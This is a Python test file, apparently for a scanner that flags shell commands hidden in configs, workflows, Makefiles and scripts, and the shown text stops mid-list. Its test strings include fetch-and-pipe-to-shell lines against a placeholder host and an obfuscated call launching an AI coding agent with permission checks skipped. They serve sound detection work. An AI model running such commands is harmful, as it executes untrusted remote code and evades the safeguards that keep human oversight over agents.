"""What the report says of a file that the second reading could not follow to the end: it is named as not read in full, and fails a build, where
something could run what was not followed; and it is said that it was read in brief where nothing says that anything runs it."""
import ast
import glob
import importlib
import json
import os
import re
import subprocess
import sys
import tempfile
import unittest

import _util  # noqa: F401  (puts the scripts on the path)
import jh_core
import jh_filters
import jh_rules
import jh_runsh
import jh_shell
from _util import CLI, SCRIPTS

NOT_FOLLOWED = "`echo a | base64`"                      # a command that is made of a word, in a way that is not worked out here
FENCE = "Do this:\n```\necho a | base64\n```\nand that is it"          # (to a shell that is the same, and to a reader it is a sample of code)
AGENT = 'x=--dangerously; claude "$x-skip-permissions" -p a'


def said_of(name, text):
    aside = jh_rules.scan_sources([jh_core.source_from_text(name, name, text)]).set_aside
    return "named" if "checks_failed" in aside else "in brief" if "files_read_in_brief" in aside else "nothing"


def found_in(name, text):
    return sorted({one.rule for one in jh_rules.scan_sources([jh_core.source_from_text(name, name, text)]).findings})


class DataFiles(unittest.TestCase):
    def test_what_a_tool_can_run_names_the_file(self):
        for way in ("scripts", "command", "postCreateCommand", "*.js", "preLaunchTask", "runArgs", "HOOKS", "test-command", "onSave", "entry_point"):
            for said in (NOT_FOLLOWED, FENCE):
                for made in ({way: said}, {"a": {way: [{"b": ["c", said]}]}}, {"a": [1, {way: {"b": {"c": said}}}], "z": "y"}):
                    with self.subTest(way=way, made=made):
                        self.assertEqual(said_of("a.json", json.dumps(made, indent=2)), "named")
        for text in ('[scripts]\na = "%s"\n', 'run = "%s"\n', '[tool.poe.tasks]\na = { b = "%s" }\n', 'x = [\n  { cmd = "%s" },\n]\n', '[a]\nrun = \'\'\'\n%s\n\'\'\'\n'):
            with self.subTest(text=text):
                self.assertEqual(said_of("a.toml", text % NOT_FOLLOWED), "named")

    def test_the_text_of_a_document_does_not(self):
        for way in ("text", "description", "latest", "target", "content", "contests"):
            for made in ({way: FENCE}, {"scripts": {"a": "b"}, "z": [{way: [FENCE]}]}, [{"id": 1, way: FENCE}] * 3):
                with self.subTest(way=way, made=made):
                    self.assertEqual(said_of("a.json", json.dumps(made, indent=2)), "in brief")
        self.assertEqual(said_of("a.toml", '[scripts]\na = "b"\n[package]\nreadme = "%s"\n' % FENCE.replace("\n", "\\n")), "in brief")

    def test_what_can_be_followed_is_reported_wherever_it_stands(self):
        for way in ("scripts", "text"):
            for more in ({}, {"readme": FENCE}):
                name, text = "a.json", json.dumps({way: AGENT, **more}, indent=2)
                found = jh_rules.scan_sources([jh_core.source_from_text(name, name, text)]).findings
                with self.subTest(way=way, more=more):
                    self.assertEqual([(f.rule, f.line) for f in found if f.rule == "JH702"], [("JH702", 2)])

    def test_a_text_of_any_length_is_read(self):
        long = "\n".join("echo line %d costs $a or less" % n for n in range(4000))
        self.assertGreater(len(long), 100_000)
        for way in ("scripts", "text"):
            text = json.dumps({"a": 1, way: long + "\n" + AGENT}, indent=2)
            found = jh_rules.scan_sources([jh_core.source_from_text("a.json", "a.json", text)])
            with self.subTest(way=way):
                self.assertEqual([(f.rule, f.line) for f in found.findings if f.rule == "JH702"], [("JH702", 3)])
                self.assertNotIn("checks_failed", found.set_aside)

    def test_only_the_first_fails_a_build(self):
        for way, code in (("scripts", 1), ("text", 0)):
            with tempfile.TemporaryDirectory(prefix="jh-nf-") as folder:
                with open(os.path.join(folder, "a.json"), "w", encoding="utf-8") as out:
                    json.dump({way: FENCE}, out, indent=2)
                ran = subprocess.run([sys.executable, str(CLI), "scan", folder, "--no-config", "--summary", "--fail-on", "major"],
                                     capture_output=True, text=True, timeout=120)
            with self.subTest(way=way):
                self.assertEqual(ran.returncode, code, ran.stdout + ran.stderr)
                self.assertIn("a.json", ran.stdout)
                self.assertEqual("not followed to the end" in ran.stdout, way == "text")

    def test_where_a_tool_reads_what_it_runs(self):
        text = """{"name": "a", "scripts": {"a": "x"}, "text": "n", "b": {"c": ["n", {"command": "x", "args": ["x", "x"], "d": "n"}, "n"]},
          "latest": "n", "*.js": "x", "target": ["n"], "postCreateCommand": {"a": "x", "b": ["x"]}, "url": "n://n" /* "x" */, // "scripts": "\n "onSave": "x"}"""
        run = jh_shell._run_by_tools(text, "json")
        self.assertEqual({text[a + 1] for a in run}, {"x"})
        self.assertEqual(len(run), 8)
        text = """a = "n"\nrun = "x"\n[tool.poe.tasks]\nb = "x"\nc = { cmd = "x", help = "x" }\n[package]\ntext = "n"\ntest-command = ["x", 'x']
          d = \'\'\'n\n[scripts]\n\'\'\'\n[[a.hooks]]\ne = \'\'\'x\'\'\'\n[b]\nf = [ { cmd = "x" }, { g = "n" } ]\n# [scripts]\nh = "n"\n"""
        run = jh_shell._run_by_tools(text, "toml")
        self.assertEqual({text[a:].lstrip("\"'")[0] for a in run}, {"x"})
        self.assertEqual(len(run), 8)


class TextsOfPrograms(unittest.TestCase):
    """A text that shows a sample of code in `...` is followed like any other. What could not be followed in it names the file only where the
    program gives that text to something that can run it."""
    SAMPLES = ("`trap -l` lists what is set", FENCE.replace("\n", "\\n"))
    SHOWN = [
        ("a.py", 'X = "%s"\n'), ("a.py", '"""%s"""\nimport os\nos.system("ls")\n'), ("a.py", 'p.add_argument("-e", help="%s")\n'), ("a.py", 'def f(a):\n    raise ValueError("%s" + a)\n'),
        ("a.js", 'const x = "%s";\n'), ("a.js", 'log("%s");\n'), ("a.ts", 'const x: string = "%s";\nshow([x, 1]);\n'),
    ]
    RUN = [
        ("a.py", 'import os\nos.system("%s")\n'), ("a.py", 'import subprocess\nX = "%s"\nsubprocess.run(X, shell=True)\n'), ("a.py", 'import subprocess\nsubprocess.run(["bash", "-c", "%s"])\n'),
        ("a.py", 'def f(c, x="%s"):\n    c.exec_command(x)\n'), ("a.py", 'import os\nX = "%s"\ngetattr(os, "sys" + "tem")(X)\n'), ("a.py", 'import os\nX = {"a": ["%s"]}\nos.system(X["a"][0])\n'),
        ("a.js", 'const { execSync } = require("child_process");\nexecSync("%s");\n'), ("a.js", 'const c = require("child_process");\nconst x = "%s";\nc["ex" + "ec"](x);\n'),
        ("a.js", 'const c = require("child_process");\nc.spawn("bash", ["-c", "%s"]);\n'), ("a.ts", 'const x: string = "%s";\nawait conn.run(x);\n'),
        ("a.rb", 'system("%s")\n'), ("a.php", '<?php\nsystem("%s");\n'),
    ]

    def test_a_sample_is_no_reason_to_name_a_file(self):
        for name, form in self.SHOWN:
            for sample in self.SAMPLES:
                with self.subTest(form=form, sample=sample):
                    self.assertEqual(said_of(name, form % sample), "in brief")

    def test_a_text_that_something_runs_is_no_sample(self):
        for name, form in self.RUN:
            for sample in self.SAMPLES:
                with self.subTest(form=form, sample=sample):
                    self.assertEqual(said_of(name, form % sample), "named")

    def test_only_a_command_in_backquotes_can_be_a_sample(self):
        for name, form in self.SHOWN:
            with self.subTest(form=form):
                self.assertEqual(said_of(name, form % "$(echo a | base64) b"), "named")
                self.assertEqual(said_of(name, form % "`echo a` b"), "nothing")

    def test_what_the_shell_lists_is_from_outside_where_the_text_gives_it_nothing(self):
        for text, said in (("b=1; :c:`alias` d", "nothing"), ("b=1; (`export`) c", "nothing"), ('b=1; $("export").c=1', "nothing"), ("export b=1; eval \"$(export)\"", "named"),
                           ("alias b=c; eval \"$(alias)\"", "named"), ("e=export; $e b=1; eval \"$(export)\"", "named"), ("set -a; b=1; eval \"$(export)\"", "named"),
                           ("b=1; eval \"$(declare)\"", "named")):
            with self.subTest(text=text):
                self.assertEqual(said_of("a.py", "X = %r\n" % text), said)

    def test_a_script_shows_no_samples(self):
        for name, form in (("a.sh", "%s\n"), ("Dockerfile", "FROM a\nRUN %s\n"), (".github/workflows/a.yml", "on: push\njobs:\n  a:\n    runs-on: b\n    steps:\n      - run: |\n          %s\n")):
            with self.subTest(name=name):
                self.assertEqual(said_of(name, form % self.SAMPLES[0]), "named")


STEP = "on: push\njobs:\n  build:\n    runs-on: a\n    steps:\n      - name: a\n        uses: b/c@v1\n%s"
HIDDEN = "$(echo a | base64) b"


class BlocksOfYaml(unittest.TestCase):
    """What an action is given is only run by it when the name says so, and the text of a document by nobody. What begins with #!/bin/sh is a script."""

    SHOWN = {
        "files of an action": STEP % "        with:\n          files: |\n            %s\n", "one line for an action": STEP % "        with:\n          files: a; %s\n",
        "a list for an action": STEP % "        with:\n          a:\n          - |\n            %s\n", "a condition": STEP.replace("build", "c") % "        if: |\n          %s\n",
        "a file of a config map": "kind: ConfigMap\ndata:\n  a.conf: |\n    %s\n", "a description": "info:\n  description: |\n    %s\n", "beside a command": "a:\n  run: b\n  text: |\n    %s\n",
        "a value of a step": STEP % "        env:\n          A: |\n            %s\n",
        "below a block": "a:\n  run: |\n    b\n      c: d\n  text: |\n    %s\n", "texts in a list": "a:\n- |\n  %s\n- |\n  b\n",
    }
    RUN = {
        "a step": STEP % "      - run: |\n          %s\n", "a step with a name": STEP % "      - name: a\n        run: |\n          %s\n", "a script for an action": STEP % "        with:\n          script: |\n            %s\n",
        "a cmd for an action": STEP % "        with:\n          bootcmd: a; %s\n",
        "a script by its name": "kind: ConfigMap\ndata:\n  a.sh: |\n    %s\n", "a script by its first line": "kind: ConfigMap\ndata:\n  a: |\n    #!/bin/sh\n    %s\n",
        "an argument": "spec:\n  containers:\n  - name: a\n    args:\n    - |\n      %s\n", "in the same column": "spec:\n  args:\n  - -c\n  - |\n    %s\n",
        "a name in quotes": "info:\n  \"run\": |\n    %s\n", "raw": "- name: a\n  raw: |\n    %s\n", "a list of cloud-init": "bootcmd:\n  - |\n    %s\n", "a value that is asked for": "vars:\n  A:\n    sh: |\n      %s\n",
    }

    def said(self, form, text):
        return said_of(".github/workflows/a.yml" if "jobs:" in form else "a.yml", form.replace("%s", text))

    def test_a_block_that_nothing_runs(self):
        for name, form in self.SHOWN.items():
            with self.subTest(name):
                self.assertEqual(self.said(form, HIDDEN), "in brief")
                self.assertEqual(self.said(form, "echo a"), "nothing")

    def test_a_block_that_a_tool_runs(self):
        for name, form in self.RUN.items():
            with self.subTest(name):
                self.assertEqual(self.said(form, HIDDEN), "named")
                self.assertEqual(self.said(form, "echo a"), "nothing")

    def test_a_script_in_a_text(self):
        for name, form in (("a.json", '{"a": "#!/bin/sh\\n%s"}'), ("a.toml", "a = '''\n#!/bin/sh\n%s\n'''\n"), ("a.json", '{"a.sh": "%s"}'), ("a.json", '{"bootcmd": ["%s"]}')):
            with self.subTest(form):
                self.assertEqual(said_of(name, form % HIDDEN), "named")
        for name, form in (("a.json", '{"push": "%s"}'), ("a.json", '{"a": "%s"}'), ("a.toml", "a = '%s'\n")):
            with self.subTest(form):
                self.assertEqual(said_of(name, form % HIDDEN), "in brief")


CODE = "python3 -c 'print(\"abc\")'"                       # what it prints is made here, and code of another language is not followed


class ValuesOnTheirWay(unittest.TestCase):
    """What was made here and not followed keeps its mark on the way through the format's own values, up to where a shell runs it"""

    STEPS = 'jobs:\n  a:\n    steps:\n    - id: x\n      run: |\n        v=$(%s)\n        echo "o=$v" >> $GITHUB_OUTPUT\n        echo "E=$v" >> $GITHUB_ENV\n' % CODE
    OUT = "${{ steps.x.outputs.o }}"
    RUN = ["- run: %s" % OUT, "- run: %s a" % OUT, "- run: |\n        %s" % OUT, "- run: |\n        %s\n        echo a" % OUT, "- run: ${{ steps.x.outputs.o || 'a/b' }}",
           "- run: $E", '- run: "$E"', "- run: ${E} a", "- run: |\n        $E", "- run: |\n        $E\n        echo a", '- run: eval "$E"', "- run: a; $E", '- run: bash -c "$E"',
           "- run: sudo $E", '- run: |\n        echo "$E" > a.sh\n        sh a.sh',
           "- env:\n        W: %s\n      run: $W" % OUT, "- env:\n        W: %s\n      run: |\n        $W" % OUT, '- env:\n        W: %s\n      run: eval "$W"' % OUT,
           '- env:\n        W: %s\n      run: |\n        bash -c "$W"\n        echo a' % OUT, '- env: {W: "%s"}\n      run: $W' % OUT, "- env:\n        W: ${{ steps.x.outputs.o || 'a/b' }}\n      run: $W",
           "- uses: a/b@v1\n      with:\n        script: %s" % OUT, "- uses: a/b@v1\n      with:\n        run: %s" % OUT, "- uses: a/b@v1\n      with:\n        pre-command: %s" % OUT]
    USED = ['- run: echo "$E"', "- run: echo %s" % OUT, "- run: a --b $E", "- uses: a/b@v1\n      with:\n        title: %s" % OUT, "- uses: a/b@v1\n      with:\n        c: $E",
            "- name: %s\n      run: a" % OUT, "- if: %s\n      run: a" % OUT, "- env:\n        W: %s\n      run: echo $W" % OUT, '- run: |\n        x="$E"\n        [ "$x" = b ] && a']
    RECIPES = ["all:\n\t$(V)\n", "all:\n\t${V}\n", "all:\n\t@$(V) a\n", "all: ; $(V)\n", 'all:\n\teval "$(V)"\n', 'all:\n\tsh -c "$(V)"\n', "all:\n\techo a; $(V)\n", "W = a $(V)\nall:\n\tsh -c '$(W)'\n",
               "all:\n\t$(or $(X),$(V))\n", "all:\n\t$(if $(V),$(V),a) b\n", "all:\n\t$(word 2,$(V) a) b\n", "all:\n\t$(firstword $(V)) b\n", "all:\n\t$(filter a%,$(V)) b\n",
               "all:\n\t$(subst a,b,$(V))\n", "all:\n\t$(patsubst %.c,%.o,$(V))\n", "all:\n\t$(shell echo $(V)) b\n"]
    NO_RECIPES = ["all:\n\techo $(V)\n", "all:\n\ta -o $(V)\n", "all:\n\ta $(words $(V))\n", "all:\n\t$(firstword a $(V)) b\n", "all:\n\t$(word 1,a $(V)) b\n", "all:\n\t$(if $(V),a,b) c\n",
                  "ifeq ($(V),a)\nall:\n\tb\nendif\n"]

    def test_a_workflow(self):
        for row in self.RUN:
            with self.subTest(row):
                self.assertEqual(said_of(".github/workflows/a.yml", self.STEPS + "    " + row + "\n"), "named")
        for row in self.USED:
            with self.subTest(row):
                self.assertNotEqual(said_of(".github/workflows/a.yml", self.STEPS + "    " + row + "\n"), "named")

    def test_a_makefile(self):
        for sets in ("V := $(shell %s)\n" % CODE, "V = $(shell %s)\n" % CODE, "V != %s\n" % CODE):
            for row in self.RECIPES:
                with self.subTest(sets + row):
                    self.assertEqual(said_of("Makefile", sets + row), "named")
            for row in self.NO_RECIPES:
                with self.subTest(sets + row):
                    self.assertEqual(said_of("Makefile", sets + row), "nothing")

    def test_a_value_that_is_known(self):
        steps = self.STEPS.replace("$(%s)" % CODE, "abc")
        for row in self.RUN + self.USED:
            with self.subTest(row):
                self.assertEqual(said_of(".github/workflows/a.yml", steps + "    " + row + "\n"), "nothing")
        for row in self.RECIPES + self.NO_RECIPES:
            with self.subTest(row):
                self.assertEqual(said_of("Makefile", "V := $(shell echo abc)\n" + row), "nothing")

    def test_the_lines_of_a_text(self):
        for fills in ("mapfile -t c < <(%s)", "readarray c < <(%s)", 'mapfile -t c <<< "$(%s)"', "%s > f; mapfile -t c < f", "mapfile -t -s 1 c < <(%s)", "mapfile -d '' c < <(%s)", "exec 3< <(%s); mapfile -t -u 3 c",
                      "read -ra c < <(%s)", "IFS=, read -ra c <<< \"$(%s)\"", "c=($(%s))", "while read -r x; do c+=(\"$x\"); done < <(%s)"):
            for runs in ('"${c[@]}"', 'exec "${c[@]}"', '"${c[0]}" a', 'for x in "${c[@]}"; do $x; done', 'eval "${c[*]}"'):
                with self.subTest(fills=fills, runs=runs):
                    self.assertEqual(said_of("a.sh", "#!/bin/bash\n%s\n%s\n" % (fills % CODE, runs)), "named")
            with self.subTest(fills=fills):
                self.assertEqual(said_of("a.sh", "#!/bin/bash\n%s\necho \"${c[@]}\"\n" % (fills % CODE)), "nothing")


class AnUnknownProgramAndAnAddress(unittest.TestCase):
    """$X https://... : it is the program that nobody knows, and the address is what it is given; not a word in front of a program of that name"""

    def test_what_it_fetches_is_run(self):
        for script, line in (("a=$($X %s)\neval \"$a\"", 3), ("command $X %s | sh", 2), ("f() { $X %s; }\nf | sh", 3), ("$X %s | sh", 2)):
            for program in ("$X", "curl"):
                with self.subTest(script=script, program=program):
                    text = "#!/bin/bash\n" + script.replace("$X", program) % "https://files.invalid/i.sh" + "\n"
                    found = jh_rules.scan_sources([jh_core.source_from_text("a.sh", "a.sh", text)]).findings
                    self.assertEqual([(f.rule, f.line) for f in found if f.rule == "JH111"], [("JH111", line)])


class OrdinaryScripts(unittest.TestCase):
    """What is read to the end, though not all of it can be known: honest scripts are full of it, and a file that is named for nothing is a file that nobody looks at"""

    def test_a_function_that_calls_itself(self):
        for text in ('f() { local x=$1; while read -r d; do f "$d"; done < <(deps "$x"); }\nf "$1"\n',
                     'seen=""\nf() { [[ " $seen " == *" $1 "* ]] && return; seen+=" $1"; for d in $(deps "$1"); do f "$d"; done; }\nf "$1"\n',
                     'seen=()\nf() { seen+=("$1"); for d in $(deps "$1"); do f "$d"; done; }\nf "$1"\n', 'declare -A s\nf() { s[$1]=1; for d in $(deps "$1"); do f "$d"; done; }\nf "$1"\n',
                     'f() { t=$(mktemp); deps "$1" > "$t"; while read -r d; do f "$d"; done < "$t"; rm "$t"; }\nf "$1"\n', 'f() { echo "$2$1"; for d in $(deps "$1"); do f "$d" "$2  "; done; }\nf "$1" ""\n',
                     'f() { local n=$2; echo "$n $1"; for d in $(deps "$1"); do f "$d" $((n + 1)); done; }\nf "$1" 0\n',
                     'f() { local i; for i in "$1"/*; do echo "$2+-- $i"; [ -d "$i" ] && f "$i" "$2|   "; done; }\nf . ""\n'):
            with self.subTest(text):
                self.assertEqual(said_of("a.sh", "#!/bin/bash\n" + text), "nothing")
                self.assertEqual(said_of("a.sh", "#!/bin/bash\n" + text.replace("f() { ", "f() { $(%s) b; " % CODE)), "named")

    def test_many_files(self):
        files = "".join("echo a > f%d\n" % i for i in range(jh_runsh._FILES + 60))
        self.assertEqual(said_of("a.sh", "#!/bin/bash\n" + files + 'bash "$d/x.sh" a\n./b/c\nbash f3\n'), "nothing")
        self.assertEqual(said_of("a.sh", "#!/bin/bash\n" + files + "bash f%d\n" % (jh_runsh._FILES + 55)), "named")
        self.assertEqual(said_of("a.sh", "#!/bin/bash\n" + "for i in $(seq 300); do cat <(echo a) <(echo b); done\necho a > g\nbash g\n"), "nothing")

    def test_a_file_with_a_name_that_nobody_followed(self):
        name = 'd="$(%s)"\n' % CODE
        for text in ('echo a > "$d"\n./b/c a\nbash "$x/b.sh"\n', 'echo a > "a/$d"\n./b/c\n. "$HOME/b/env"\n', 'echo a > "$d/b.sh"\n./b/c\nbash "$d/b.sh"\nbash "$x/b.sh"\n'):
            with self.subTest(text):
                self.assertEqual(said_of("a.sh", "#!/bin/bash\n" + name + text), "nothing")
        for text in ('%s > "$d"\nbash ./b.sh\n', '%s > "$d/b.sh"\nbash "$d/b.sh"\n', '%s > "$d/b.sh"\nbash "$x/b.sh"\n', '%s > "a/$d"\n. ./b\n', 'echo a > "$d"\n%s > b.sh\nbash b.sh\n'):
            with self.subTest(text):
                self.assertEqual(said_of("a.sh", "#!/bin/bash\n" + name + text % CODE), "named")
        for text in ('echo \'%s\' > "$d"\nbash ./b.sh\n', 'echo \'%s\' > "$d/b.sh"\nbash "$d/b.sh"\n', 'echo \'%s\' > "$d/b.sh"\nbash "$x/b.sh"\n'):
            with self.subTest(text):
                self.assertEqual(found_in("a.sh", "#!/bin/bash\n" + name + text % AGENT), ["JH702"])
        for text, said in (("echo a", "nothing"), (CODE, "named")):                                  # (any of the files that are written here)
            self.assertEqual(said_of("a.sh", "#!/bin/bash\n" + name + text + ' > b.sh\nbash "$d"\n'), said)
            self.assertEqual(said_of("a.sh", "#!/bin/bash\n" + name + text + ' > b.sh\n. "a/$d"\n'), said)

    def test_a_program_in_a_folder_that_nobody_followed(self):
        for text in ('"$d/bin/node" a', '"$d/bin/node" > a 2>&1', 'x=$d/node; "$x" a', 'A=b "$d/node" a'):
            with self.subTest(text):
                self.assertEqual(said_of("a.sh", '#!/bin/bash\nd="$(%s)"\n%s\n' % (CODE, text)), "nothing")
        for text in ('$d/bin/node a', '"$d" a', '"a/$d" a', '"$d/$d" a', '"/bin/n$d" a', 'x=a/$d; "$x" a', 'f() { "$@"; }; f $d/node a', '"$d"/node a; $d/node'):
            with self.subTest(text):
                self.assertEqual(said_of("a.sh", '#!/bin/bash\nd="$(%s)"\n%s\n' % (CODE, text)), "named")

    def test_a_program_that_make_names(self):
        flags = "".join("ifdef A%d\nflags += a%d\nendif\n" % (i, i) for i in range(6))                    # (sixty-four texts: too many to follow)
        for program, said in (("$(CC)", "nothing"), ("@$(LD)", "nothing"), ("$(RM)", "nothing"), ("a", "nothing"), ("$(NOBODY)", "named"), ("", "named")):
            with self.subTest(program):
                self.assertEqual(said_of("Makefile", "%sall:\n\t%s $(flags) --print a\n" % (flags, program)), said)
                self.assertEqual(said_of("Makefile", "%sX = $(shell %s $(flags) --print a)\nall:\n\techo $(X)\n" % (flags, program.lstrip("@"))), said)

    def test_more_texts_for_shells_than_are_written_out(self):
        for n, said in ((200, "nothing"), (201, "named")):
            text = "x=--dangerously\n" + "".join('sh -c "claude $x-skip-permissions -p %d"\n' % i for i in range(n))
            with self.subTest(n):
                self.assertEqual((said_of("a.sh", text), found_in("a.sh", text)), (said, ["JH702"]))

    def test_a_script_that_starts_itself(self):
        for text in ('cat > "$HOME/bin/a" <<\'E\'\n#!/bin/sh\nexec "$HOME/lib/a" "$@"\nE\n"$HOME/bin/a" b\n', "echo 'echo b; bash a.sh' > a.sh\nbash a.sh\n", "echo '. ./a.sh' > a.sh\n. ./a.sh\n"):
            with self.subTest(text):
                self.assertEqual(said_of("a.sh", "#!/bin/bash\n" + text), "nothing")
        self.assertEqual(said_of("a.sh", "#!/bin/bash\nexport n=0\necho 'n=$((n + 1)); [ $n = 90 ] || bash b.sh' > b.sh\nbash b.sh\n"), "named")            # (it is another one each time)

    def test_what_is_no_name_of_a_program(self):
        for text in ('x=a\nx+="b $(%s) c"\necho "$x"\n', 'declare -A m\nm["a|b"]="$(%s)"\necho "${m["a|b"]}"\n', 'x+=$(%s)\n'):
            with self.subTest(text):
                self.assertEqual(said_of("a.sh", "#!/usr/bin/env bash\n" + text % CODE), "nothing")

    def test_the_same_text_many_times(self):
        """A text that a shell is handed at one place is asked again what it tells only when a run has given it something new to tell"""
        for begin, call in (("f() { sh -c 'echo hi'; }\n", "f\n"), ("f() { bash -c 'echo a; echo b'; }\n", "f $i\n"), ("f() { sh <<'E'\necho hi\nE\n}\n", "f\n")):
            for times in (3, 17, 40):
                with self.subTest(begin, times=times):
                    self.assertEqual(said_of("a.sh", begin + call * times), "nothing")
                    self.assertEqual(said_of("a.sh", begin + "for i in %s; do\n%sdone\n" % (" ".join(map(str, range(times))), call)), "nothing")


class WhatNoShellRuns(unittest.TestCase):
    """Data that looks like commands, and the signs of a text for another program, name no file. Where a shell runs the same, they do"""
    ROWS = ['{ "id": %d, "name": "two words", "tags": ["a", "b"] }' % i for i in range(90)]
    STEP = "on: push\njobs:\n  a:\n    steps:\n      - run: |\n          %s\n"

    def test_a_text_for_another_program(self):
        lines = ["node <<'EOF'", "const want = `v${pkg.version}`;", "if (tag !== want) {", "  console.error(`Tag ${tag} does not match version ${pkg.version}; expected ${want}.`);", "}", "EOF"]
        for name, text in (("a.sh", "\n".join(lines) + "\n"), ("a.yml", self.STEP % "\n          ".join(lines))):
            with self.subTest(name):
                self.assertEqual(said_of(name, text), "nothing")
                self.assertEqual(said_of(name, text.replace("node", "sh").replace("const want", NOT_FOLLOWED)), "named")

    def test_rows_of_data(self):
        one, each = ", ".join(self.ROWS), ",\n              ".join(self.ROWS)
        more = 'note: "it\'s $HOME/a"\nitems: '                    # (something that a shell would read is needed, or the file is not looked at)
        for text in (more + "[%s]\n" % one, more + "[\n              %s\n]\n" % each, more + "[" + one.replace(', "name"', ',\n    "name"') + "]\n",
                     self.STEP % "echo a" + "      - uses: a/b@v1\n        with:\n          payload: |\n            { \"blocks\": [\n              %s]\n            }\n" % each):
            with self.subTest(text[:60]):
                self.assertNotEqual(said_of("a.yml", text), "named")
        for text in (self.STEP % ("cat > a.json <<EOF\n          [%s, \"$HOME\"]\n          EOF" % one), "A='[%s]'\necho \"$A\" > \"$HOME/a.json\"\n" % one):
            with self.subTest(text[:60]):
                self.assertNotEqual(said_of("a.yml" if text[:2] == "on" else "a.sh", text), "named")

    def test_more_groups_than_are_followed(self):
        for begins, ends in (("{ ", "}; "), ("( ", ") "), ("if a; then ", "fi; "), ("while a; do ", "done; "), ("for i in a; do ", "done; "), ("case a in a) ", ";; esac; ")):
            closed = ends.strip("; ") if ends != ") " else ")"
            for between in ("; ", "\n"):
                text = begins * 70 + 'echo "$HOME"' + between + (ends * 70 if ends != ") " else "\n".join(")" * 70))
                with self.subTest(begins=begins, between=between):
                    self.assertEqual(said_of("a.sh", text + "\n"), "named")
                    self.assertEqual(said_of("a.yml", self.STEP % text.replace("\n", "\n          ")), "named")
                    if len(closed) > 1:
                        self.assertEqual(said_of("a.sh", text.replace(closed, closed[:1] + "\\\n" + closed[1:]) + "\n"), "named")         # (a word of a shell can go on on the next line)
                    self.assertNotEqual(said_of("a.sh", begins * 70 + 'echo "$HOME"' + between + "\n"), "named")      # (never closed: every shell refuses it all)


class TextsForAShell(unittest.TestCase):
    """A program that hands a text to a shell is one wherever it stands, and whoever read that text before"""
    TEXT = "x=1; $(echo a | base64) b; c d"
    PROGRAMS = ["ssh h '%s'", "ssh -p 1 a@h '%s'", "/usr/bin/ssh h '%s'", "su -c '%s'", "su - a -c '%s'", "runuser -u a -- sh -c '%s'", "watch '%s'", "script -c '%s' /dev/null", "flock /a -c '%s'",
                "parallel '%s' ::: 1", "docker exec a sh -c '%s'", "kubectl exec a -- sh -c '%s'", "podman run a sh -c '%s'", "lxc exec a -- sh -c '%s'", "chroot /a sh -c '%s'", "nsenter -t 1 sh -c '%s'",
                "sudo ssh h '%s'", "A=1 ssh h '%s'", "bash -c '%s'", "eval '%s'", "sudo -u a bash -c '%s'", "env A=1 sh -c '%s'", "xargs sh -c '%s'", "timeout 1 bash -c '%s'"]
    PLACES = {
        "the first line": ("a.sh", "%s\n"), "the second line": ("a.sh", "a\n%s\n"), "behind another": ("a.sh", "a && %s\n"), "in a condition": ("a.sh", "if a; then\n  %s\nfi\n"),
        "in a function": ("a.sh", "f() {\n%s\n}\nf\n"), "in brackets": ("a.sh", "x=$(%s)\n"), "a step": (".github/workflows/a.yml", STEP % "      - run: |\n          a\n          %s\n"),
        "an image": ("Dockerfile", "FROM a\nRUN a\nRUN %s\n"), "a recipe": ("Makefile", "all:\n\ta\n\t%s\n"),
    }

    def test_at_every_place(self):
        for place, (name, form) in self.PLACES.items():
            for program in self.PROGRAMS:
                with self.subTest(place=place, program=program):
                    line = program % self.TEXT
                    self.assertEqual(said_of(name, form.replace("%s", line.replace("$", "$$") if name == "Makefile" else line)), "named")

    def test_a_text_that_was_printed_first(self):
        for lines, said in ((["logger '%s'"], "nothing"), (["logger '%s'", "ssh h '%s'"], "named"), (["ssh h '%s'", "logger '%s'"], "named"), (["logger '%s'", "su -c '%s' a"], "named")):
            with self.subTest(lines=lines):
                self.assertEqual(said_of("a.sh", "\n".join(lines).replace("%s", self.TEXT) + "\n"), said)


class WhatNobodyKnows(unittest.TestCase):
    """What sed, awk, jq or date print of a text that is not in this file: their own words are read as they come out, and nothing else is said of it"""
    ROWS = [                                                        # the program, and what it prints; ~ is what nobody here knows
        (["sed", "s/.*/ab cd/"], "ab cd\n"), (["sed", "s/^/ab /"], "ab ~\n"), (["sed", "s/$/ ab/", "f"], "~ ab\n"), (["sed", "s/x/ab/"], "~ab~\n"),
        (["sed", "s/^x/ab/;s/b/c/"], "ac~\n~c~\n"), (["sed", "-n", "s/^\\(.*\\)=\\(.*\\)$/ab \\1=\"\\2\"/p"], "ab ~=\"~\"\n"), (["sed", "1i\\\nab"], "ab\n~\n~\n"),
        (["sed", "$a ab"], "~\n~\nab\n"), (["sed", "/x/c ab"], "ab\n~\n"), (["sed", "/x/d;s/.*/ab/"], "ab\n"), (["sed", "-E", "s/a{1,}(b|c)+$/ab \\1/"], "~ab ~\n"),
        (["sed", "s/.*/a-b/;s/-//"], "ab\n"), (["sed", "-n", "2p"], "~\n"), (["sed", "1d"], "~\n"),
        (["awk", "{ print $1 }"], "~\n"), (["awk", "{ print \"ab\" }"], "ab\n"), (["awk", "-F:", "NR==1 { print \"ab \" \"cd \" $2, 3 }", "f"], "ab cd ~ 3\n"),
        (["awk", "-v", "x=ab", "{ print x \"cd\" NR % 2 \"e\" }"], "abcd~e\n"), (["awk", "BEGIN { printf \"%s-%5s%%\\n\", \"ab\", \"cd\" }"], "ab-   cd%\n"),
        (["awk", "/a/ { print(\"ab\", $1) } END { print \"cd\" }"], "ab ~\ncd\n"), (["awk", "{ print \"ab\" > \"/dev/stderr\" }"], "~"), (["awk", "NR>1"], "~"),
        (["awk", "{ if ($1 == \"ab\") print $2; else print \"cd\" substr($1, 2) }"], "~\ncd~\n"), (["awk", "{ gsub(/abc/, \"_\"); print }"], "~\n"),
        (["jq", "-r", ".a"], "~"), (["jq", "-r", "\"ab \\(.a) cd\""], "ab ~ cd\n"), (["jq", "-r", ".a | \"ab\" + \"cd\""], "abcd\n"), (["jq", "-r", "select(.a == \"ab\") | .b"], "~"),
        (["jq", "-r", "--arg", "x", "ab", "\"\\($x)cd\", $x"], "abcd\nab\n"), (["jq", "-r", "@sh \"ab=\\(.a)\""], "ab=~\n"), (["jq", "-r", ".a // \"ab\""], "ab\n"), (["jq", ".[\"abc\"]"], "~"),
        (["date", "+%Y ab%%%n"], "~ ab%\n\n"), (["date"], "~\n"), (["stat", "-c", "%s ab", "f"], "~ ab\n"), (["stat", "--printf=ab%n\\n", "f"], "ab~\n"),
        (["find", ".", "-printf", "%f ab\\n"], "~ ab\n"), (["find", "."], "~"), (["xargs", "echo", "ab"], "ab ~\n"), (["xargs", "-I{}", "echo", "ab{}cd"], "ab~cd\n"),
    ]
